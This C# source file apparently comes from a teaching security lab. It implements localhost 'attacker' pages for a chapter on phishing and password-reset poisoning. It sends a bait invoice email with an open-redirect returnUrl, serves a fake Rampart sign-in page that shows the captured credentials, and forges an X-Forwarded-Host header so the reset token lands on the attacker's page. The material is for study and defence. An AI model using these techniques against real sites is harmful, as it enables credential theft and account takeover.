using System.Net;
using Rampart.Web.Infrastructure;
using Rampart.Web.Lab;
using Microsoft.AspNetCore.Mvc;

namespace Rampart.Web.Chapters.Ch15.Attacker;

// The attacker's pages for the chapter 15 hands-on trials. Rampart itself serves them, on the
// port right after its own (5002 next to 5001, like the chapter 4 attacker's site):
// to the browser it is another site. They do what an attacker does with their own tools:
//   /panel              sends the bait email (15.1) and requests the reset with the forged Host (15.2);
//   /session-expired    the page the 15.1 victim lands on, which imitates Rampart;
//   /reset-password     the page the poisoned 15.2 link leads to.
public static class AttackerPages
{
    public const string HttpClientName = "truffatore";

    // The attacker's site ports: 5002 for normal use, 5102 for the instance used for the book's screenshots.
    private static readonly string[] Hosts = ["localhost:5002", "localhost:5102"];

    public static void Map(IEndpointRouteBuilder app)
    {
        var site = app.MapGroup("").RequireHost(Hosts).AllowAnonymous().DisableAntiforgery();

        site.MapGet("/panel", (string? fatto) => Html(Panel(fatto)));

        // 15.1 The bait email to Lumen Optics: a link to the REAL Rampart sign-in, with ReturnUrl here.
        site.MapPost("/panel/email", async (HttpContext http, IEmailSender mail) =>
        {
            string link = $"{RampartUrl(http)}/login?returnUrl={Uri.EscapeDataString($"https://{http.Request.Host}/session-expired")}";
            await mail.SendAsync("orders@lumenoptics.example", "Your October invoice is ready",
                "Dear customer,\n\nyour October invoice is available in the Paper & Co. portal.\n" +
                $"Sign in to see it:\n{link}\n\nBest regards,\nPaper & Co. Accounting");
            return Results.Redirect("/panel?done=email");
        });

        // 15.2 The reset request for the victim, with the forged host name. The attacker sends it
        // with their own tool: here the server of this page does it. The Lab trial cookie travels
        // with the request, so the chosen version of the code answers.
        site.MapPost("/panel/reset", async ([FromForm] string? username, HttpContext http, IHttpClientFactory clients) =>
        {
            var request = new HttpRequestMessage(HttpMethod.Post, $"{RampartUrl(http)}/forgot-password")
            {
                Content = new FormUrlEncodedContent(new Dictionary<string, string> { ["Username"] = username ?? "" }),
            };
            request.Headers.Add("X-Forwarded-Host", http.Request.Host.Value);
            string? trial = http.Request.Cookies[ActiveTrial.CookieName];
            if (trial is not null)
                request.Headers.Add("Cookie", $"{ActiveTrial.CookieName}={trial}");
            using var response = await clients.CreateClient(HttpClientName).SendAsync(request);
            return Results.Redirect($"/panel?done=reset-{(int)response.StatusCode}");
        });

        site.MapGet("/session-expired", () => Html(ExpiredSession(null)));
        site.MapPost("/session-expired", ([FromForm] string? username, [FromForm] string? password) =>
            Html(ExpiredSession((username ?? "", password ?? ""))));

        site.MapGet("/reset-password", (string? token) => Html(StolenToken(token ?? "")));
    }

    // Rampart sits on the port right before the attacker's.
    private static string RampartUrl(HttpContext http) =>
        $"https://localhost:{(http.Request.Host.Port ?? 5002) - 1}";

    private static IResult Html(string body) => Results.Content(body, "text/html; charset=utf-8");

    private static string E(string text) => WebUtility.HtmlEncode(text);

    private static string Page(string title, string body, bool imitateRampart = false) =>
        $$"""
        <!doctype html><html lang="en"><head><meta charset="utf-8">
        <title>{{title}}</title>
        <style>
          body { font-family: system-ui, "Segoe UI", sans-serif; margin: 0; background: {{(imitateRampart ? "#F1F5F9" : "#f6f3ee")}}; color: #1F2937; }
          .flag { background: #7a1f1f; color: #fff; padding: 8px 16px; font-size: 14px; }
          .wrap { max-width: 760px; margin: 0 auto; padding: 32px; }
          .card { background: #fff; border: 1px solid #e0d8cc; border-radius: 12px; padding: 28px; margin-bottom: 20px; }
          .login { width: 380px; margin: 48px auto; background: #fff; border-radius: 6px; padding: 32px; box-shadow: 0 2px 6px rgba(0,0,0,.15); }
          label { display: block; font-size: 14px; margin: 12px 0 4px; }
          input { width: 100%; box-sizing: border-box; padding: 8px 10px; border: 1px solid #CBD5E1; border-radius: 6px; font: inherit; }
          button { margin-top: 16px; font-size: 15px; padding: 10px 20px; border: 0; border-radius: 6px; background: #0F766E; color: #fff; cursor: pointer; }
          .loot { background: #FDECEA; border: 1px solid #B42318; color: #B42318; border-radius: 8px; padding: 16px; }
          code { background: #f3f4f6; padding: 2px 6px; border-radius: 4px; }
        </style></head><body>
        <div class="flag">Rampart Lab page: it pretends to be an attacker's site (another address).</div>
        {{body}}</body></html>
        """;

    private static string Panel(string? done) => Page("Attacker's panel", $$"""
        <div class="wrap">
          <h1>Attacker's panel</h1>
          {{(done == "email" ? "<p class=\"loot\">Bait email sent to Lumen Optics. Now play the victim: open the Rampart Fake mailbox.</p>" : "")}}
          {{(done?.StartsWith("reset-") == true ? "<p class=\"loot\">Reset request sent to Rampart with this site's host name. Now play the victim: open the Rampart Fake mailbox.</p>" : "")}}
          <div class="card">
            <h2>Case 15.1 · Bait email</h2>
            <p>Sends Lumen Optics an email that looks like it comes from Paper &amp; Co. The link leads to the real
            Rampart sign-in, but after sign-in it sends the user back here.</p>
            <form method="post" action="/panel/email"><button>Send the bait email</button></form>
          </div>
          <div class="card">
            <h2>Case 15.2 · Reset with a forged Host</h2>
            <p>Asks Rampart to reset the victim's password, declaring this address as the site name
            (the <code>X-Forwarded-Host</code> header).</p>
            <form method="post" action="/panel/reset">
              <label for="username">Victim's username</label>
              <input id="username" name="username" value="anna">
              <button>Request the reset for the victim</button>
            </form>
          </div>
        </div>
        """);

    private static string ExpiredSession((string User, string Password)? stolen) => Page("Sign in · Rampart",
        stolen is null
            ? """
              <div class="login">
                <h2 style="margin:0 0 4px">Rampart</h2>
                <p style="color:#64748B;margin:0 0 20px">Paper &amp; Co. demo business app</p>
                <p style="background:#FEF3C7;border-radius:6px;padding:10px 12px;font-size:14px">Your session has expired. For your security, please enter your credentials again.</p>
                <form method="post" action="/session-expired">
                  <label for="username">Username</label><input id="username" name="username">
                  <label for="password">Password</label><input id="password" name="password" type="password">
                  <button style="width:100%">Sign in</button>
                </form>
              </div>
              """
            : $$"""
              <div class="wrap"><div class="loot">
                <h2>The attacker received the credentials</h2>
                <p>Username: <code>{{E(stolen.Value.User)}}</code><br>Password: <code>{{E(stolen.Value.Password)}}</code></p>
                <p>The victim started from a link to the real Rampart sign-in: after signing in, Rampart sent them here.</p>
              </div></div>
              """,
        imitateRampart: stolen is null);

    private static string StolenToken(string token) => Page("Reset your password", $$"""
        <div class="wrap"><div class="loot">
          <h2>The attacker received the reset code</h2>
          <p>Code: <code>{{E(token)}}</code></p>
          <p>The link was in the real Rampart email, but it pointed to this site. With the code the attacker
          chooses a new password for the victim and signs in in their place.</p>
        </div></div>
        """);
}
